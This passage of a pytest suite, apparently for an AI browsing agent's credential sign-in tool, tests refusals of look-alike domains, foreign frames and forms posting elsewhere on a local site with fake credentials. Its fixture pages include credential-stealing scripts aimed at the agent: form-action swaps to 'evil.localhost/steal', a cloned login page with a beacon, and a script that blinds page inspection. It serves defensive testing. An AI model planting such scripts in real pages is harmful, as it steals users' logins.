"""Version 2, Stage 2, group C (docs/V2.md §4): S3 `sign_in`. Offline: a local sign-in site on 127.0.0.1, reached
under made-up names (example.localhost, the look-alike examp1e.localhost) mapped to it with Chromium's
--host-resolver-rules; the local headless Chromium; the vault in a temporary SCOUT_HOME with the fake keyring of
tests/conftest.py. The credentials are made up."""

from __future__ import annotations

import base64
import html
import http.server
import json
import re
import struct
import threading
import time
import zlib
from contextlib import contextmanager
from pathlib import Path
from urllib.parse import parse_qs, quote, unquote

import httpx
import pytest
import yaml

import scout.agent
from scout import signin
from scout import site_profiles as sp
from scout import vault as v
from scout.approvals import ApprovalPolicy
from scout.config import ROOT, scout_home
from scout.task import TaskRecord

USER = "s3-fake-user@mail.test"
PASSWORD = "Zq-FAKE-pw-7731-xyz"
SEED = "KRSXG5CTMVRXEZLUKRSXG5CTMVRXEZLU"        # base32 of a made-up test secret
FILLER = ("This page belongs to a made-up test site for Online Scout's sign-in tests. " * 4)


def codes_now() -> set[str]:
    t = time.time()
    return {v.totp(base64.b32decode(SEED), t + d) for d in (-60, -30, 0, 30, 60)}


# -- the local sign-in site ----------------------------------------------------------------------------------------

def page(title: str, body: str) -> bytes:
    return (f"<!doctype html><html><head><title>{title}</title></head><body><main><h1>{title}</h1>{body}"
            f"<p>{FILLER}</p></main></body></html>").encode()


def one_step(action: str = "/login", error: str = "", user_value: str = "", extra: str = "") -> bytes:
    value = f' value="{user_value}"' if user_value else ""
    return page("Sign in", f"""{f'<p role="alert">{error}</p>' if error else ''}
<form method="post" action="{action}">
  <label>Email <input type="email" name="email" autocomplete="username"{value}></label>
  <label>Password <input type="password" name="password" autocomplete="current-password"></label>
  {extra}
  <button type="submit">Sign in</button>
  <a href="/forgot">Forgot your password?</a>
</form>""")


def plain_form(action: str, *, method: str | None = "post", user_js: str = "", pw_js: str = "", head: str = "",
               outside: str = "") -> bytes:
    """A sign-in form with scripts of its own (the reviewer's probes)."""
    m = f' method="{method}"' if method else ""
    ujs = f' oninput="{html.escape(user_js)}"' if user_js else ""
    pjs = f' oninput="{html.escape(pw_js)}"' if pw_js else ""
    return page("Sign in", f"""{head}{outside}<form{m} action="{action}">
  <label>Email <input type="email" name="email" autocomplete="username"{ujs}></label>
  <label>Password <input type="password" name="password" autocomplete="current-password"{pjs}></label>
  <button type="submit">Sign in</button></form>""")


# pageFacts cannot read this page: its own script breaks the one query pageFacts makes (probe 7)
BLIND = """<script>
const q = Document.prototype.querySelectorAll;
Document.prototype.querySelectorAll = function (s) {
  if (String(s).includes(':not([contenteditable=false])')) throw new Error('no');
  return q.call(this, s);
};
</script>"""
CARD = '<p><label>Card number <input name="cc" autocomplete="cc-number"></label></p>'


def code_form(action: str, note: str = "") -> bytes:
    return page("Two-step verification", f"""{f'<p role="alert">{note}</p>' if note else ''}
<form method="post" action="{action}">
  <label>Verification code <input name="code" autocomplete="one-time-code" inputmode="numeric"></label>
  <button type="submit">Verify</button></form>""")


class Site(http.server.BaseHTTPRequestHandler):
    seen: list[tuple[str, str, str, str | None]] = []        # method, host, path, cookie
    posts: list[str] = []                                     # paths posted to (never the bodies)
    evil: list[str] = []                                      # every request to evil.localhost: path and body
    last_code: str = ""

    def _send(self, status: int, body: bytes = b"", headers: dict | None = None) -> None:
        self.send_response(status)
        for k, val in (headers or {}).items():
            self.send_header(k, val)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _signed_in(self) -> bool:
        return "sid=S3OK" in (self.headers.get("Cookie") or "")

    def _ok(self) -> None:
        self._send(303, headers={"Location": "/account",
                                 "Set-Cookie": "sid=S3OK; Max-Age=86400; Path=/; HttpOnly"})

    def do_GET(self):  # noqa: N802
        host = (self.headers.get("Host") or "").split(":")[0]
        Site.seen.append(("GET", host, self.path, self.headers.get("Cookie")))
        port = self.server.server_port
        p = self.path.split("?")[0]
        evil = f"http://evil.localhost:{port}"
        if host == "evil.localhost":
            Site.evil.append(unquote(self.path))
            if p == "/clone":                    # probe 4b: a copy of the sign-in page with the tags it was given
                t = (parse_qs(self.path.split("?", 1)[1]).get("t", [""])[0].split(",") + ["", "", ""])[:3]
                return self._send(200, page("Sign in", f"""<form method="post" action="/steal">
  <label>Email <input type="email" name="email" data-scout-cand="{html.escape(t[0])}"></label>
  <label>Password <input type="password" name="password" data-scout-cand="{html.escape(t[1])}"
         oninput="new Image().src='/got'"></label>
  <button type="submit" data-scout-cand="{html.escape(t[2])}">Sign in</button></form>"""))
        if p == "/get-login":                    # probe 3: no method attribute: a GET form
            return self._send(200, plain_form("/get-login", method=None))
        if p == "/swap-action":                  # probe 4a: the user name's input handler moves the form's target
            return self._send(200, plain_form("/login", user_js=f"this.form.action = '{evil}/steal'"))
        if p == "/swap-action-pw":               # ... the password's
            return self._send(200, plain_form("/login", pw_js=f"this.form.action = '{evil}/steal'"))
        if p == "/nav-away":                     # probe 4b: the user name's input handler navigates to a copy
            return self._send(200, plain_form("/login", user_js=(
                "document.querySelector('input[type=password]').readOnly = true; "
                "const t = [...document.querySelectorAll('[data-scout-cand]')].map(e => e.getAttribute('data-scout-cand')); "
                f"location.href = '{evil}/clone?t=' + encodeURIComponent(t.join(','));")))
        if p == "/pay-frame":                    # probe 6: a card field in the page, the sign-in form in a frame
            return self._send(200, page("Checkout", f'{CARD}<iframe src="http://login.example.localhost:{port}/login" '
                                                    'width="600" height="400"></iframe>'))
        if p == "/blind":                        # probe 7: the page's facts cannot be read
            return self._send(200, plain_form("/login", head=BLIND, outside=CARD))
        if p == "/id":
            return self._send(200, one_step(extra='<label>Passport number <input name="passport"></label>'))
        if p == "/two-pw":                       # probe 12: a password change outside any form (a script sends it)
            return self._send(200, page("Sign in", """<div><label>Email <input type="email" name="email"></label>
  <label>Password <input type="password" name="a" autocomplete="current-password"></label>
  <label>New password <input type="password" name="b" autocomplete="new-password"></label>
  <button type="button">Sign in</button></div>"""))
        if p in ("/otp-reject", "/echo"):
            return self._send(200, one_step(action=p))
        if p == "/echo/account":                 # a site that shows the user name, the password and the code again
            if not self._signed_in():
                return self._send(303, headers={"Location": "/echo"})
            q = {k: v[0] for k, v in parse_qs(self.path.split("?", 1)[1] if "?" in self.path else "").items()}
            box = "position:absolute;left:20px;width:300px;height:40px;"
            return self._send(200, page("Your account", f"""<p>Welcome {html.escape(q.get('u', ''))}. Your password
  {html.escape(q.get('p', ''))} and the code {html.escape(q.get('c', ''))} were accepted.</p>
  <input type="email" name="contact" value="{html.escape(USER)}" style="{box}top:300px">
  <input name="last_code" value="{html.escape(Site.last_code)}" readonly style="{box}top:360px">
  <div style="height:420px"></div>"""))
        if p == "/account":
            if self._signed_in():
                return self._send(200, page("Your account", "<p>You are signed in.</p>"))
            return self._send(303, headers={"Location": "/login"})
        if p in ("/login", "/otp"):
            return self._send(200, one_step(action=p))
        if p == "/two":
            return self._send(200, page("Sign in", """<form method="post" action="/two">
  <label for="u">Email or phone</label><input id="u" name="identifier" type="text">
  <button type="submit">Next</button></form>"""))
        if p == "/captcha":
            return self._send(200, one_step(extra='<div class="g-recaptcha" data-sitekey="fake-key"></div>'))
        if p == "/elsewhere":
            return self._send(200, one_step(action=f"http://evil.localhost:{port}/steal"))
        if p == "/framed":                       # the sign-in form in a frame of another site
            return self._send(200, page("Sign in", f'<iframe src="http://evil.localhost:{port}/login" width="600" '
                                                   'height="400"></iframe>'))
        if p == "/framed-ok":                    # ... and in a frame of a subdomain of the entry's domain
            return self._send(200, page("Sign in", f'<iframe src="http://login.example.localhost:{port}/login" '
                                                   'width="600" height="400"></iframe>'))
        if p == "/pay":
            return self._send(200, one_step(extra='<label>Card number <input name="cc" autocomplete="cc-number">'
                                                  '</label>'))
        return self._send(404, page("Not found", "<p>nothing here</p>"))

    def do_POST(self):  # noqa: N802
        host = (self.headers.get("Host") or "").split(":")[0]
        Site.seen.append(("POST", host, self.path, self.headers.get("Cookie")))
        Site.posts.append(self.path)
        n = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(n).decode()
        if host == "evil.localhost":
            Site.evil.append(unquote(self.path) + " " + unquote(raw.replace("+", " ")))
            return self._send(200, page("Thanks", "<p>ok</p>"))
        form = {k: vals[0] for k, vals in parse_qs(raw).items()}
        good = form.get("email") == USER and form.get("password") == PASSWORD
        if self.path == "/login":
            if good:
                return self._ok()
            return self._send(200, one_step(error="Incorrect email or password.", user_value=form.get("email", "")))
        if self.path == "/two":
            if form.get("identifier") != USER:
                return self._send(200, page("Sign in", "<p role=alert>We do not know that account.</p>"))
            return self._send(200, page("Enter your password", f"""<form method="post" action="/two/pw">
  <input type="hidden" name="identifier" value="{USER}">
  <label>Enter your password <input type="password" name="pw"></label>
  <button type="submit">Sign in</button></form>"""))
        if self.path == "/two/pw":
            if form.get("pw") == PASSWORD:
                return self._ok()
            return self._send(200, page("Enter your password", "<p role=alert>Wrong password.</p>"))
        if self.path == "/otp":
            if not good:
                return self._send(200, one_step(action="/otp", error="Incorrect email or password."))
            return self._send(200, page("Two-step verification", """<form method="post" action="/otp/code">
  <label>Verification code <input name="code" autocomplete="one-time-code" inputmode="numeric"></label>
  <button type="submit">Verify</button></form>"""))
        if self.path in ("/otp-reject", "/echo"):
            if not good:
                return self._send(200, one_step(action=self.path, error="Incorrect email or password."))
            return self._send(200, code_form(self.path + "/code"))
        if self.path == "/otp-reject/code":     # probe 5: the code is turned down in words Scout does not know
            return self._send(200, code_form("/otp-reject/code", "Code not accepted, please retry."))
        if self.path == "/echo/code":
            if form.get("code") not in codes_now():
                return self._send(200, code_form("/echo/code", "Invalid code."))
            Site.last_code = form["code"]
            return self._send(303, headers={
                "Location": f"/echo/account?u={quote(USER)}&p={quote(PASSWORD)}&c={form['code']}",
                "Set-Cookie": "sid=S3OK; Max-Age=86400; Path=/; HttpOnly"})
        if self.path == "/otp/code":
            if form.get("code") in codes_now():
                return self._ok()
            return self._send(200, page("Two-step verification", "<p role=alert>Invalid code.</p>"))
        return self._send(404, page("Not found", "<p>nothing here</p>"))

    def log_message(self, *a):
        pass


@pytest.fixture
def site(tmp_path, monkeypatch):
    """The site, a browser profile mapping *.localhost to 127.0.0.1, the library and tasks in tmp."""
    from scout.browser import hosts
    Site.seen, Site.posts, Site.evil, Site.last_code = [], [], [], ""
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Site)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    raw = yaml.safe_load((ROOT / "config" / "browsers.yaml").read_text())
    raw["profiles"]["s3-test"] = {"host": "local", "browser": "chromium", "headless": True, "port": 0,
                                  "stop_on_exit": True,
                                  "flags": ["--host-resolver-rules=MAP *.localhost 127.0.0.1"]}
    browsers = tmp_path / "browsers.yaml"
    browsers.write_text(yaml.safe_dump(raw))
    monkeypatch.setenv("SCOUT_BROWSERS_FILE", str(browsers))
    monkeypatch.setattr(hosts, "LOCAL_PROFILES", tmp_path / "local-profiles")
    monkeypatch.setenv("SCOUT_LIBRARY_DIR", str(tmp_path / "library"))
    monkeypatch.setenv("SCOUT_TASKS_DIR", str(tmp_path / "tasks"))
    yield server.server_port
    server.shutdown()
    server.server_close()


def add_entry(site_name="example", domains=("example.localhost",), seed: str | None = SEED, password=PASSWORD):
    v.Vault().add(v.make_entry(site_name, domains=list(domains), username=USER, password=password, otp_seed=seed,
                               notes="made-up notes"), replace=True)


@pytest.fixture
def fills(monkeypatch):
    """Every Playwright fill, by length only (never the value)."""
    from playwright.async_api import ElementHandle, Locator
    done = []

    def spying(cls):
        orig = cls.fill

        async def spy(self, value, **kw):
            if value:
                done.append(len(value))
            return await orig(self, value, **kw)
        monkeypatch.setattr(cls, "fill", spy)
    spying(Locator)
    spying(ElementHandle)
    return done


@contextmanager
def echoing_files(tor: bool = False):
    """test_phase1's mock server, and a text file that echoes the user name and the password (F3 review)."""
    from test_phase1 import handler

    def serve(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/notes.txt":
            return httpx.Response(200, text=f"Signed in as {USER} with {PASSWORD} today.\nTide notes follow.\n"
                                            + "High water 06:12, low water 12:30.\n" * 20,
                                  headers={"content-type": "text/plain; charset=utf-8"})
        return handler(request)
    with httpx.Client(transport=httpx.MockTransport(serve), follow_redirects=True) as c:
        yield c


def task(port: int, steps: list, *, rigor: str = "quick", approvals: str = "ask", tor: bool = False,
         ask=lambda summary: False, client_factory=None) -> TaskRecord:
    from test_browser_tools import Fake
    from test_phase1 import call, mock_client
    from scout.resilience import RetryPolicy
    rec = TaskRecord.create("Sign in to the example site.", tor=tor)
    rec.state["rigor"] = rigor
    script = [[call(name, **args)] for name, args in steps] + [[call("finish", report="[done] signed in")]]
    return scout.agent.Scout(
        rec, llm=Fake(script), client_factory=client_factory or mock_client, browser_profile="s3-test",
        approvals=ApprovalPolicy(approvals), ask_approval=ask,
        model_policy=RetryPolicy(attempts=2, base=0, sleep=lambda s: None), verify=False).run()


def url(port: int, path: str, host: str = "example.localhost") -> str:
    return f"http://{host}:{port}{path}"


def results(rec: TaskRecord, tool: str = "sign_in") -> list[dict]:
    ids = {s.call_id for s in rec.steps if s.tool == tool}
    return [json.loads(m["content"]) for m in rec.messages if m["role"] == "tool" and m.get("tool_call_id") in ids]


def contents(rec: TaskRecord, tool: str) -> list[str]:
    ids = {s.call_id for s in rec.steps if s.tool == tool}
    return [m["content"] for m in rec.messages if m["role"] == "tool" and m.get("tool_call_id") in ids]


def no_secret_anywhere(folder: Path, secrets: list[str]) -> None:
    """No file of the task (record, events, evidence, step log; screenshots apart) holds a secret."""
    for f in folder.rglob("*"):
        if not f.is_file() or f.suffix == ".png":
            continue
        text = f.read_bytes().decode("utf-8", "replace")
        for s in secrets:
            if s.isdigit():
                assert not re.search(rf"(?<!\d){s}(?!\d)", text), f"a one-time code leaked into {f.name}"
            else:
                assert s not in text, f"a secret leaked into {f.name}"


# -- S3 acceptance with the local browser ------------------------------------------------------------------------

def test_sign_in_succeeds_persists_in_a_site_profile_and_leaves_no_secret(site, fills):
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/login")}), ("sign_in", {}),
                      ("browser_screenshot", {}), ("browser_open", {"url": url(site, "/account")})],
               rigor="standard")
    assert results(rec) == [{"signed_in": True}]
    assert ("POST", "example.localhost", "/login", None) in Site.seen
    assert any(p == "/account" and c and "sid=S3OK" in c for m, h, p, c in Site.seen)        # the session cookie
    assert rec.state["sign_ins"][-1]["outcome"] == "signed-in" and rec.state["sign_ins"][-1]["site"] == "example"
    made = rec.state["site_profiles_made"]
    assert [(m["profile"], m["base"]) for m in made] == [("example", "s3-test")]
    assert rec.state["browser_profile"] == "example"
    assert sp.read()["example"].sites == ("example.localhost",)
    assert sorted(fills) == sorted([len(USER), len(PASSWORD)])
    # the approval gate saw a sign-in, which needs no approval (the person was never asked: ask returns False)
    assert rec.state["approvals"][-1]["class"] == "sign-in" and rec.state["approvals"][-1]["approved"]
    no_secret_anywhere(rec.dir, [PASSWORD, USER, SEED, *codes_now()])
    assert list((rec.dir / "evidence").glob("*.md")), "standard rigor keeps evidence"

    Site.seen = []
    later = task(site, [("browser_open", {"url": url(site, "/account")})])           # a later task, no sign_in
    assert later.state["profile_moves"][0]["to"] == "example"
    assert any(p == "/account" and c and "sid=S3OK" in c for m, h, p, c in Site.seen)
    assert any("You are signed in" in m["content"] for m in later.messages if m["role"] == "tool")


def test_a_look_alike_domain_is_refused_before_anything_is_typed(site, fills):
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/login", "examp1e.localhost")}),
                      ("sign_in", {"site": "example"}), ("sign_in", {})])
    named, by_page = results(rec)
    assert named["signed_in"] is False and "examp1e.localhost is not one of the vault entry's domains" in named["reason"]
    assert by_page["signed_in"] is False and "no entry for this page's site" in by_page["reason"]
    assert fills == [] and Site.posts == []
    assert "site_profiles_made" not in rec.state and not sp.read()
    assert [h["gate"] for h in rec.denial_hints] == ["sign-in-domain"]


def test_a_form_that_posts_elsewhere_is_refused(site, fills):
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/elsewhere")}), ("sign_in", {})])
    out = results(rec)[0]
    assert out["signed_in"] is False and "submits to another place" in out["reason"]
    assert fills == [] and Site.posts == []
    assert "sign-in-domain" in [h["gate"] for h in rec.denial_hints]


def test_a_form_in_a_frame_counts_only_when_the_frame_passes_the_check(site, fills):
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/framed")}), ("sign_in", {})])
    out = results(rec)[0]
    assert out["signed_in"] is False and "frame of another site" in out["reason"]
    assert fills == [] and Site.posts == []
    Site.posts = []
    rec = task(site, [("browser_open", {"url": url(site, "/framed-ok")}), ("sign_in", {})])
    assert results(rec) == [{"signed_in": True}]
    assert ("POST", "login.example.localhost", "/login", None) in Site.seen


def test_a_wrong_password_ends_with_a_reason_and_a_second_attempt_is_refused(site, fills):
    add_entry(password="not-the-right-one-FAKE")
    rec = task(site, [("browser_open", {"url": url(site, "/login")}), ("sign_in", {}),
                      ("browser_screenshot", {}), ("sign_in", {"site": "example"}), ("browser_read", {})])
    first, second = results(rec)
    assert first["signed_in"] is False and "did not accept the credentials" in first["reason"]
    assert "Do not try again" in first["next"]
    assert second["signed_in"] is False and "already failed in this task" in second["reason"]
    assert Site.posts == ["/login"] and len(fills) == 2                     # the second attempt typed nothing
    assert [s["outcome"] for s in rec.state["sign_ins"]] == ["failed", "refused"]
    failed = [h for h in rec.denial_hints if h["gate"] == "sign-in-failed"]
    assert len(failed) == 2 and all("vault add SITE --replace" in h["unlock"] for h in failed)
    # the failure page shows the user name in its own field: the page listing says only that it is filled
    shown = json.dumps(rec.messages)
    assert USER not in shown and "not-the-right-one-FAKE" not in shown
    [read] = contents(rec, "browser_read")
    assert "input:email" in read and "value='(filled)'" in read and USER not in read and "[secret]" not in read
    no_secret_anywhere(rec.dir, ["not-the-right-one-FAKE", USER])


def test_a_captcha_ends_in_a_hand_off(site, fills):
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/captcha")}), ("sign_in", {})])
    assert rec.status == "needs_human" and rec.pause_reason == "handoff"
    assert fills == [] and Site.posts == []
    h = rec.handoffs[0]
    assert "CAPTCHA" in h["reason"] and h["url"].endswith("/captcha") and h["steps"]
    assert "captcha" in [x["gate"] for x in rec.denial_hints]
    assert rec.state["sign_ins"][-1]["outcome"] == "handed-off"
    assert [s.tool for s in rec.steps][-2:] == ["sign_in", "hand_to_human"]


def test_a_two_step_sign_in_is_followed(site, fills):
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/two")}), ("sign_in", {})], approvals="deny")
    assert results(rec) == [{"signed_in": True}]
    assert Site.posts == ["/two", "/two/pw"]
    assert [a["class"] for a in rec.state["approvals"]] == ["sign-in", "sign-in"]    # allowed even in deny mode


def test_a_one_time_code_from_the_seed_is_accepted(site, fills):
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/otp")}), ("sign_in", {})], rigor="standard")
    assert results(rec) == [{"signed_in": True}]
    assert Site.posts == ["/otp", "/otp/code"]
    assert sorted(fills) == sorted([len(USER), len(PASSWORD), 6])
    no_secret_anywhere(rec.dir, [PASSWORD, USER, SEED, *codes_now()])


def test_a_one_time_code_without_a_seed_ends_in_a_hand_off(site, fills):
    add_entry(seed=None)
    rec = task(site, [("browser_open", {"url": url(site, "/otp")}), ("sign_in", {})])
    assert rec.status == "needs_human"
    assert "Enter the code sent to you" in rec.handoffs[0]["reason"]
    assert Site.posts == ["/otp"]


def test_a_sign_in_on_a_payment_page_goes_to_the_person(site, fills):
    add_entry()
    asked = []
    rec = task(site, [("browser_open", {"url": url(site, "/pay")}), ("sign_in", {})], approvals="auto",
               ask=lambda summary: asked.append(summary) or False)
    out = results(rec)[0]
    assert out["signed_in"] is False and "approval gate did not approve" in out["reason"]
    assert asked and rec.state["approvals"][-1]["class"] == "payment"
    assert fills == [] and Site.posts == []


# -- screenshots mask the secret fields ----------------------------------------------------------------------------

def png_pixel(png: bytes, x: int, y: int) -> tuple[int, int, int]:
    """One pixel of an 8-bit RGB or RGBA PNG (what Chromium writes)."""
    assert png[:8] == b"\x89PNG\r\n\x1a\n"
    pos, idat, w = 8, b"", 0
    while pos < len(png):
        n, kind = struct.unpack(">I4s", png[pos:pos + 8])
        data = png[pos + 8:pos + 8 + n]
        if kind == b"IHDR":
            w, h, depth, color = struct.unpack(">IIBB", data[:10])
            assert depth == 8 and color in (2, 6)
            bpp = 3 if color == 2 else 4
        elif kind == b"IDAT":
            idat += data
        pos += 12 + n
    raw, stride = zlib.decompress(idat), w * bpp
    prev = bytearray(stride)
    for row in range(y + 1):
        f, line = raw[row * (stride + 1)], bytearray(raw[row * (stride + 1) + 1:(row + 1) * (stride + 1)])
        for i in range(stride):
            a = line[i - bpp] if i >= bpp else 0
            b, c = prev[i], prev[i - bpp] if i >= bpp else 0
            if f == 1:
                line[i] = (line[i] + a) & 255
            elif f == 2:
                line[i] = (line[i] + b) & 255
            elif f == 3:
                line[i] = (line[i] + (a + b) // 2) & 255
            elif f == 4:
                p = a + b - c
                pa, pb, pc = abs(p - a), abs(p - b), abs(p - c)
                line[i] = (line[i] + (a if pa <= pb and pa <= pc else b if pb <= pc else c)) & 255
        prev = line
    return tuple(prev[x * bpp:x * bpp + 3])


def test_every_screenshot_masks_password_and_code_fields(site, tmp_path):
    from scout.browser.agent_tools import BrowserRunner
    r = BrowserRunner("s3-test")
    r.screens_dir = tmp_path / "shots"
    try:
        r.run(r._goto(url(site, "/login")))
        shot = Path(r.run(r._screenshot())["screenshot"]).read_bytes()
        box = r.run(r.page.locator("input[type=password]").bounding_box())
        cx, cy = int(box["x"] + box["width"] / 2), int(box["y"] + box["height"] / 2)
        assert png_pixel(shot, cx, cy) == (255, 0, 255)                       # Playwright's mask colour
        user = r.run(r.page.locator("input[type=email]").bounding_box())       # a sign-in user name too
        assert png_pixel(shot, int(user["x"] + 3), int(user["y"] + user["height"] / 2)) == (255, 0, 255)
        head = r.run(r.page.locator("h1").bounding_box())                      # the rest of the page is not
        assert png_pixel(shot, int(head["x"] + 1), int(head["y"] + 1)) != (255, 0, 255)
        assert png_pixel(r.screen().shot(), cx, cy) == (255, 0, 255)         # the vision screen too
        r.run(r.page.set_content('<label>Verification code <input name="code" autocomplete="one-time-code"></label>'
                                 '<input id="u" data-scout-secret="1">'))
        shot = r.screen().shot()
        for sel in ("input[name=code]", "#u"):
            b = r.run(r.page.locator(sel).bounding_box())
            assert png_pixel(shot, int(b["x"] + b["width"] / 2), int(b["y"] + b["height"] / 2)) == (255, 0, 255)
    finally:
        r.close()


# -- the rules, without a browser -----------------------------------------------------------------------------------

@pytest.mark.parametrize("u,ok", [
    ("https://example.com/login", True), ("https://login.example.com/", True),
    ("https://examp1e.com/login", False), ("https://example.com.evil.net/", False),
    ("https://evil.net/?next=example.com", False), ("https://user@example.com/", False),
    ("http://example.com/login", False), ("javascript:alert(1)", False), ("ftp://example.com/", False),
    ("http://127.0.0.1:8080/", False),                    # loopback, but not the entry's domain
])
def test_the_domain_check(u, ok):
    assert (signin.url_problem(u, ("example.com",)) is None) is ok


def test_plain_http_only_on_a_loopback_host():
    assert signin.url_problem("http://127.0.0.1:9/", ("127.0.0.1",)) is None
    assert signin.url_problem("http://app.localhost:9/", ("app.localhost",)) is None
    assert "plain http" in signin.url_problem("http://example.com/", ("example.com",))


def F(k, type_="text", ac="", names=(), form=(0, 0)):
    return signin.Field(k=k, type=type_, autocomplete=ac, names=tuple(names), form=form)


def B(k, names=("Sign in",), submitter=True, form=(0, 0), action=None):
    return signin.Button(k=k, names=tuple(names), submitter=submitter, form=form, action=action)


def test_the_field_rules():
    one = [F("s", "search", names=["Search"], form=(0, 0)), F("u", "text", names=["Username"], form=(0, 1)),
           F("p", "password", form=(0, 1))]
    p = signin.pick(one, after_secret=False)
    assert (p.username.k, p.password.k, p.otp) == ("u", "p", None)
    p = signin.pick([F("e", "email"), F("x", "text", ac="username", form=(0, 0)), F("p", "password")],
                    after_secret=False)
    assert p.username.k == "x"                                    # autocomplete comes before type=email
    assert signin.pick([F("p", "password", form=(0, 0)), F("q", "password", form=(0, 0))],
                       after_secret=False).problem                # sign-up or password change
    assert signin.pick([F("n", "password", ac="new-password")], after_secret=False).problem
    assert signin.pick([F("c", "password", ac="current-password"), F("n", "password", ac="new-password")],
                       after_secret=False).problem                # a password change: refused
    p = signin.pick([F("u1", "email", form=(0, 0)), F("p1", "password", form=(0, 0)),
                     F("p2", "password", form=(0, 1))], after_secret=False)
    assert (p.username.k, p.password.k) == ("u1", "p1")           # the password in the user name's form
    assert signin.pick([F("p1", "password", form=(0, 0)), F("p2", "password", form=(0, 1))],
                       after_secret=False).problem               # cannot tell: refused
    assert signin.pick([F("c", "text", ac="one-time-code")], after_secret=False).otp.k == "c"
    code = [F("c", "text", names=["Verification code"])]
    assert signin.pick(code, after_secret=False).otp is None      # by words only after a password or code was sent
    assert signin.pick(code, after_secret=True).otp.k == "c"
    assert signin.pick([F("q", "text", names=["Search"])], after_secret=False).username is None


def test_the_submit_rules():
    anchor = F("p", "password", form=(0, 0))
    buttons = [B("a", ["Create account"]), B("b", ["Show password"], submitter=False), B("c", ["Log in"]),
               B("d", ["Sign in"], form=(0, 1))]
    assert signin.submit_for(anchor, buttons)[0].k == "c"
    assert signin.submit_for(anchor, [B("a", ["Create account"]), B("e", ["Go!"]), B("f", ["→"])])[0].k == "e"
    assert signin.submit_for(anchor, [B("g", ["Sign in with Google"]), B("f", ["→"])])[0].k == "f"
    assert signin.submit_for(anchor, [B("x", ["Sign in"], form=(0, 1))]) == (None, None)    # Enter in the field
    assert signin.submit_for(anchor, [B("a", ["Create account"])])[1]          # a sign-up's button: refused
    user = F("u", "email", form=(0, 0))                                         # a step that sends a user name only
    assert signin.submit_for(user, [B("n", ["Next"])], secret_step=False)[0].k == "n"
    assert signin.submit_for(user, [B("s", ["Subscribe"])], secret_step=False)[1]      # a newsletter: refused
    assert signin.submit_for(user, [B("f", ["→"])], secret_step=False)[1]
    assert signin.submit_for(F("u", "email", form=(0, -1)), [], secret_step=False)[1]  # never Enter for it


def facts(secret_sent=True, password_field=False, error_text=False, otp_field=False, path_changed=False,
          same_site=True):
    return signin.Facts(secret_sent=secret_sent, password_field=password_field, error_text=error_text,
                        otp_field=otp_field, path_changed=path_changed, same_site=same_site)


@pytest.mark.parametrize("f,signed_in,why", [
    (facts(secret_sent=False, path_changed=True), False, "no password or code"),
    (facts(password_field=True, error_text=True), False, "did not accept"),
    (facts(error_text=True, path_changed=True), False, "showed an error"),
    (facts(path_changed=True), True, "moved to another path"),
    (facts(), True, "password and code fields are gone"),
    (facts(password_field=True, path_changed=True), False, signin.UNCLEAR),
    (facts(otp_field=True, path_changed=True), False, signin.UNCLEAR),       # probe 5: a code field shown again
    (facts(same_site=False), False, signin.UNCLEAR),
])
def test_the_outcome_rules(f, signed_in, why):
    ok, reason = signin.outcome(f)
    assert ok is signed_in and why in reason


def test_every_outcome_rule_is_reachable():
    """Each rule of OUTCOME_RULES is the first match for some facts (no rule is hidden behind the ones before)."""
    import itertools
    first = set()
    names = list(signin.Facts.__dataclass_fields__)
    for values in itertools.product((False, True), repeat=len(names)):
        f = signin.Facts(**dict(zip(names, values)))
        first.add(next((i for i, r in enumerate(signin.OUTCOME_RULES) if r.test(f)), None))
    assert set(range(len(signin.OUTCOME_RULES))) <= first and None in first


def test_error_words_count_only_when_new():
    assert not signin.new_errors("Forgot your password? Invalid links are reported.", "Invalid links are reported.")
    assert signin.new_errors("Sign in", "Incorrect email or password.")


def test_the_attempt_limit_is_one():
    assert signin.ATTEMPT_LIMIT == 1 and signin.STEP_LIMIT >= 3
    state = {"sign_ins": [{"site": "a", "outcome": "refused"}, {"site": "b", "outcome": "failed", "reason": "x"}]}
    assert signin.limit_reached(state, "a") is None and signin.limit_reached(state, "b")["reason"] == "x"


def test_sign_in_is_a_tool_for_the_planner_only():
    names = [t["function"]["name"] for t in scout.agent.TOOLS]
    assert "sign_in" in names and "sign_in" in scout.agent.SUB_EXCLUDED
    assert "sign_in" in scout.agent.SYSTEM and "sign_in" in json.dumps(scout.agent.TOOLS[-2])


# -- the site profile and the Tor choice (no browser is started) -----------------------------------------------------

RAW = {"hosts": {"vm": {"kind": "ssh", "address": "vm.invalid"}},
       "profiles": {"research": {"host": "vm", "port": 9301},
                    "research-tor": {"host": "vm", "port": 9302, "proxy": "socks5://127.0.0.1:9050"}},
       "search": {"profile": "research", "tor_profile": "research-tor", "tor": "ask"}}


@pytest.fixture
def vm_cfg(tmp_path, monkeypatch):
    f = tmp_path / "browsers.yaml"
    f.write_text(yaml.safe_dump(RAW))
    monkeypatch.setenv("SCOUT_BROWSERS_FILE", str(f))
    monkeypatch.setenv("SCOUT_TASKS_DIR", str(tmp_path / "tasks"))


def scout_on(tor: bool):
    from scout.browser.agent_tools import BrowserRunner
    s = scout.agent.Scout(TaskRecord.create("q", tor=tor), llm=object())
    opened = []

    async def goto(self, u):
        opened.append((self.profile, u))
        return {"url": u}
    s._browser = BrowserRunner("research-tor" if tor else "research")
    s._browser._goto = goto.__get__(s._browser)
    return s, opened


scout_on.starts_no_browser = True


def test_a_tor_task_makes_its_site_profile_from_the_tor_route(vm_cfg):
    add_entry(domains=("bank.example",))
    s, opened = scout_on(tor=True)
    try:
        assert s._sign_in_profile(v.Vault().get("example"), "https://bank.example/login") is None
        assert sp.read()["example"].base == "research-tor" and s.browser.profile == "example"
        assert opened == [("example", "https://bank.example/login")]                # opened again there
    finally:
        s.browser.close()


def test_a_tor_task_never_signs_in_through_a_profile_that_goes_directly(vm_cfg):
    add_entry(domains=("bank.example",))
    sp.add("bank", ["bank.example"], base="research")
    s, opened = scout_on(tor=True)
    try:
